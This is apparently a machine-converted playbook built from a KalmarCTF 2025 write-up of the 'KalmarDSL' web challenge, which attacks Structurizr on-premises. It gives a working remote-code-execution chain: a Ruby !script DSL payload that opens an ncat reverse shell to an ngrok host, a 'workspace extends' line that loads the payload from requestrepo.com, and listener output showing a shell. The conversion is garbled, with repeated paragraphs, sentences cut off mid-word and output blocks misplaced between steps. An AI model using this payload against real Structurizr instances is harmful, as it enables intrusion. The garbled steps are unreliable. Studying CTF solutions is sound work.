---
id: challenge-kalmardsl-284742
name: KalmarDSL
description: Solved by: @siunam 14 solves / 366 points Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆
category: web
triggers: [kalmardsl, general, kalmarctf 2025]
tools: [nmap, netcat, python, file, git, docker, dig]
artifacts: [.yml, .zip, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-ed77bcdff66c
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# KalmarDSL

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-ed77bcdff66c.json` (`TECH-9A0C39E6FE1DE409`)
**Source validation:** `imported`

## When to use

- KalmarDSL
- general
- KalmarCTF 2025

## Steps

### 1. Enumeration

Index page: In here, we can see that this web application uses Structurizr, which is a software that allows users to create multiple software architecture diagrams from a single model. It also supports the C4 model for visualizing software architecture. Let's see how this challenge setup the Structurizr! In this challenge, we can download a file: In handout/docker-compose.yml, we can see that it has 1 service, tomcat: And it'll build the Docker image based on handout/Dockerfile's instructions. L

```bash
┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarDSL)-[2025.03.13|14:36:50(HKT)]
└> file handout.zip
handout.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarDSL)-[2025.03.13|14:36:53(HKT)]
└> unzip handout.zip
Archive:  handout.zip
   creating: handout/
  inflating: handout/Dockerfile
 extracting: handout/flag.txt
  inflating: handout/would.c
  inflating: handout/docker-compose.yml
```

**Expected:** [...] # Build challenge WAR file FROM gradle:jdk17-noble AS gradlebuilder WORKDIR / RUN git clone https://github.com/structurizr/ui.git structurizr-ui RUN git clone https://github.com/structurizr/onpremises.git structurizr-onpremises WORKDIR /structurizr-onpremises # Target: structurizr/onpremises v3.1.0 RUN git reset --hard c11ff7c3986529839ba4cf9c6fd9efa3b9045f1c RUN echo 'structurizrVersion=3.1.0' > gradle.properties ... [...] # Fix 'bug' in structurizr/onpremises: the !script tag didn't work

### 2. Enumeration (command 2)

Index page: In here, we can see that this web application uses Structurizr, which is a software that allows users to create multiple software architecture diagrams from a single model. It also supports the C4 model for visualizing software architecture. Let's see how this challenge setup the Structurizr! In this challenge, we can download a file: In handout/docker-compose.yml, we can see that it has 1 service, tomcat: And it'll build the Docker image based on handout/Dockerfile's instructions. L Documented artifact: services: tomcat: build: . ports: # People might already have stuff running on port 8080, so use less popular port 8281 - "8281:8080" container_name: struct-container restart: unless-stopped

**Expected:** [...] # Build challenge WAR file FROM gradle:jdk17-noble AS gradlebuilder WORKDIR / RUN git clone https://github.com/structurizr/ui.git structurizr-ui RUN git clone https://github.com/structurizr/onpremises.git structurizr-onpremises WORKDIR /structurizr-onpremises # Target: structurizr/onpremises v3.1.0 RUN git reset --hard c11ff7c3986529839ba4cf9c6fd9efa3b9045f1c RUN echo 'structurizrVersion=3.1.0' > gradle.properties ... [...] # Fix 'bug' in structurizr/onpremises: the !script tag didn't work

### 3. Enumeration (command 3)

Index page: In here, we can see that this web application uses Structurizr, which is a software that allows users to create multiple software architecture diagrams from a single model. It also supports the C4 model for visualizing software architecture. Let's see how this challenge setup the Structurizr! In this challenge, we can download a file: In handout/docker-compose.yml, we can see that it has 1 service, tomcat: And it'll build the Docker image based on handout/Dockerfile's instructions. L

```bash
# Build read flag binary
FROM gcc:latest AS gccbuilder
WORKDIR /
COPY would.c /
RUN gcc -o would would.c
```

**Expected:** [...] # Build challenge WAR file FROM gradle:jdk17-noble AS gradlebuilder WORKDIR / RUN git clone https://github.com/structurizr/ui.git structurizr-ui RUN git clone https://github.com/structurizr/onpremises.git structurizr-onpremises WORKDIR /structurizr-onpremises # Target: structurizr/onpremises v3.1.0 RUN git reset --hard c11ff7c3986529839ba4cf9c6fd9efa3b9045f1c RUN echo 'structurizrVersion=3.1.0' > gradle.properties ... [...] # Fix 'bug' in structurizr/onpremises: the !script tag didn't work

### 4. Exploitation

Armed with above information, we can gain RCE and get a reverse shell via the following steps: 1. Host our own DSL file, which executes arbitrary Ruby code via the !script tag 2. Submit our DSL payload, where it uses the extends keyword to set the restricted mode to false Setup a netcat listener: Setup port forwarding: Host our own DSL file: Note: Since ngrok free plan only allows 1 instance, I'll host this file on requestrepo.com. Submit our DSL payload: Submit and profit! Flag: kalmar{Y0_d4wg_

```bash
┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarDSL)-[2025.03.13|16:41:20(HKT)]
└> nc -lnvp 4444
Listening on 0.0.0.0 4444
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarDSL)-[2025.03.13|16:41:21(HKT)] └> ngrok tcp 4444 [...] Forwarding tcp://0.tcp.ap.ngrok.io:11310 -> localhost:4444 [...] ... ┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarDSL)-[2025.03.13|16:41:20(HKT)] └> nc -lnvp 4444 [...] Connection received on 127.0.0.1 47932 /bin/sh: 0: can't access tty; job control turned off $ whoami; id; hostname tomcatuser uid=999(tomcatuser) gid=999(tomcatgroup) groups=999(tomcatgroup) c1dd053b8164 $

### 5. Exploitation (command 2)

Armed with above information, we can gain RCE and get a reverse shell via the following steps: 1. Host our own DSL file, which executes arbitrary Ruby code via the !script tag 2. Submit our DSL payload, where it uses the extends keyword to set the restricted mode to false Setup a netcat listener: Setup port forwarding: Host our own DSL file: Note: Since ngrok free plan only allows 1 instance, I'll host this file on requestrepo.com. Submit our DSL payload: Submit and profit! Flag: kalmar{Y0_d4wg_ Documented artifact: workspace { !script ruby { value = `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|ncat 0.tcp.ap.ngrok.io 11310 >/tmp/f` } }

**Expected:** ┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarDSL)-[2025.03.13|16:41:21(HKT)] └> ngrok tcp 4444 [...] Forwarding tcp://0.tcp.ap.ngrok.io:11310 -> localhost:4444 [...] ... ┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarDSL)-[2025.03.13|16:41:20(HKT)] └> nc -lnvp 4444 [...] Connection received on 127.0.0.1 47932 /bin/sh: 0: can't access tty; job control turned off $ whoami; id; hostname tomcatuser uid=999(tomcatuser) gid=999(tomcatgroup) groups=999(tomcatgroup) c1dd053b8164 $

### 6. Exploitation (command 3)

Armed with above information, we can gain RCE and get a reverse shell via the following steps: 1. Host our own DSL file, which executes arbitrary Ruby code via the !script tag 2. Submit our DSL payload, where it uses the extends keyword to set the restricted mode to false Setup a netcat listener: Setup port forwarding: Host our own DSL file: Note: Since ngrok free plan only allows 1 instance, I'll host this file on requestrepo.com. Submit our DSL payload: Submit and profit! Flag: kalmar{Y0_d4wg_ Documented artifact: workspace extends http://kmfe5wjp.requestrepo.com/exploit.dsl { }

**Expected:** ┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarDSL)-[2025.03.13|16:41:21(HKT)] └> ngrok tcp 4444 [...] Forwarding tcp://0.tcp.ap.ngrok.io:11310 -> localhost:4444 [...] ... ┌[siunam♥Mercury]-(~/ctf/KalmarCTF-2025/web/KalmarDSL)-[2025.03.13|16:41:20(HKT)] └> nc -lnvp 4444 [...] Connection received on 127.0.0.1 47932 /bin/sh: 0: can't access tty; job control turned off $ whoami; id; hostname tomcatuser uid=999(tomcatuser) gid=999(tomcatgroup) groups=999(tomcatgroup) c1dd053b8164 $

## Placeholders to review

`HKT`, `FROM`, `WORKDIR`, `COPY`, `RUN`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
